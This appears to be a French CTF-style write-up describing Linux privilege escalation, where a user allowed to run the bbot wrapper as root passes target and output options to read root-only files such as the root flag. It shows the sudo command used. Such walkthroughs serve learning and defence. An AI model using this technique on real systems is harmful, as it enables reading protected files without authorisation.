---
icon: terminal
---

# Sudo (binaire bbot) - Élévation de privilèges Linux

### Sudo - bbot (binary)

Vérification des droits sudo :

```bash
sudo -l 
```

L’utilisateur peut exécuter `/usr/local/bin/bbot` en root.

<figure><img src="../../.gitbook/assets/image (517).png" alt=""><figcaption></figcaption></figure>

Contenu de `/usr/local/bin/bbot` :

```python
#!/opt/pipx/venvs/bbot/bin/python
# -*- coding: utf-8 -*-
import re
import sys
from bbot.cli import main
if __name__ == '__main__':
    sys.argv[0] = re.sub(r'(-script\.pyw|\.exe)?$', '', sys.argv[0])
    sys.exit(main())
```

<figure><img src="../../.gitbook/assets/image (519).png" alt=""><figcaption></figcaption></figure>

### Exploitation :

Ce script transmet simplement les arguments à la fonction principale de `bbot`. Comme nous pouvons contrôler les arguments fournis, nous pouvons exploiter une fonctionnalité de `bbot` pour lire n’importe quel fichier — y compris ceux qui sont accessibles uniquement par l’utilisateur **root**.

Après avoir consulté l’aide ou la documentation d’utilisation de `bbot`, nous avons identifié des options permettant de spécifier un fichier cible ainsi qu’un répertoire de sortie :

```bash
sudo /usr/local/bin/bbot -t /root/root.txt -o /tmp/root -d
```

**Explication :**

* `-t /root/root.txt` : définit le fichier cible à traiter.
* `-o /tmp/root` : spécifie le répertoire de sortie (là où les résultats seront stockés).
* `-d` : active le mode débogage, au cas où des informations supplémentaires seraient nécessaires.

Comme le script s’exécute avec les privilèges **root** et qu’aucune validation des entrées n’est effectuée, cela nous permet de lire des fichiers arbitraires, y compris le fichier final contenant le **flag root**.

<figure><img src="../../.gitbook/assets/image (521).png" alt=""><figcaption></figcaption></figure>
